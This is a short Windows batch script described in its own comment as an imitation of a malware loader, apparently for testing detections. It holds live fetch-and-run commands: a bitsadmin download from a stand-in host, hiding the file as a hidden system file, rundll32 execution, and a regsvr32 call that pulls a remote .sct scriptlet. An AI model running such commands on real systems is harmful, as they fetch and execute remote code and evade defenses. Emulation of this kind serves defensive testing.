@echo off
rem imitation of a loader: downloads a "DLL" with BITS, hides it and runs it through rundll32 and regsvr32
bitsadmin /transfer upd /download /priority foreground http://cdn.example-loader.net/x.dll "%PUBLIC%\x.dll" >nul 2>&1
copy /y "%SystemRoot%\System32\shell32.dll" "%PUBLIC%\x.dll" >nul
attrib +h +s "%PUBLIC%\x.dll"
rundll32.exe "%PUBLIC%\x.dll",Control_RunDLL
regsvr32 /s /u /i:http://cdn.example-loader.net/x.sct scrobj.dll
whoami /priv >nul
